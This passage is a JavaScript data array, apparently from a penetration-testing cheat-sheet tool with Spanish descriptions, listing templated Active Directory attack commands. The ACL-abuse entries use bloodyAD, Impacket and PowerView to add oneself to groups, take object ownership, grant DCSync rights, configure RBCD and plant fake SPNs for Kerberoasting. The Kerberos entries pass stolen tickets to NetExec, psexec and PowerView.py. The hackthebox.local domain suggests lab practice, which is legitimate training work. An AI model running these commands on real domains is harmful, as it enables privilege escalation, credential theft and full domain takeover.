        title: "BloodyAD: Add to Group",
        description: "Abuso de GenericAll / GenericWrite sobre un Grupo para agregarse a sí mismo.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' add groupMember '{target_group}' '{user}'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "Impacket: WriteOwner",
        description: "Cambiar el propietario de un objeto si se tiene WriteOwner.",
        command: "impacket-owneredit -action write -new-owner '{user}' -target '{target_user}' {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "Impacket: WriteDacl (DCSync)",
        description: "Otorgarse derechos de DCSync sobre el dominio mediante WriteDacl.",
        command: "impacket-dacledit -action write -rights DCSync -principal '{user}' -target-dn 'DC=hackthebox,DC=local' {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: RBCD (GenericWrite on Computer)",
        description: "Configurar Resource-Based Constrained Delegation si se tiene GenericWrite sobre un equipo.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' set rbcd '{target_computer}' '{controlled_computer}'"
    },
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Set-DomainObject (Targeted Kerberoast)",
        description: "Añadir un SPN a un usuario (GenericWrite) para hacerle Kerberoasting.",
        command: "Set-DomainObject -Identity '{target_user}' -Set @{serviceprincipalname='fake/spn'} -Verbose"
    },
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Add-DomainObjectAcl (DCSync)",
        description: "Otorgar DCSync rights abusando de WriteDacl en el dominio.",
        command: "Add-DomainObjectAcl -TargetIdentity 'DC=hackthebox,DC=local' -PrincipalIdentity '{user}' -Rights DCSync -Verbose"
    }

,

    // ==========================================
    // LINUX - PASS THE TICKET (KRB5CCNAME)
    // ==========================================
    {
        os: "linux",
        category: "Kerberos",
        title: "NetExec: Pass-The-Ticket",
        description: "Autenticarse usando un ticket Kerberos (.ccache) en lugar de contraseña. Requiere exportar KRB5CCNAME.",
        command: "export KRB5CCNAME=ticket.ccache\nnxc smb {fqdn} -k --use-kcache"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Impacket: Pass-The-Ticket",
        description: "Ejecutar cualquier herramienta de Impacket usando un ticket Kerberos.",
        command: "export KRB5CCNAME=ticket.ccache\nimpacket-psexec {domain}/{user}@{fqdn} -k -no-pass"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "BloodyAD: Pass-The-Ticket",
        description: "Ejecutar operaciones LDAP con BloodyAD usando un ticket Kerberos.",
        command: "export KRB5CCNAME=ticket.ccache\nbloodyAD --host {fqdn} -d {domain} -u '{user}' -k"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "PowerView.py: Pass-The-Ticket",
        description: "Ejecutar consultas con PowerView.py usando un ticket Kerberos.",
        command: "export KRB5CCNAME=ticket.ccache\npython3 powerview.py {domain}/{user}@{fqdn} -k -no-pass"
    }

];
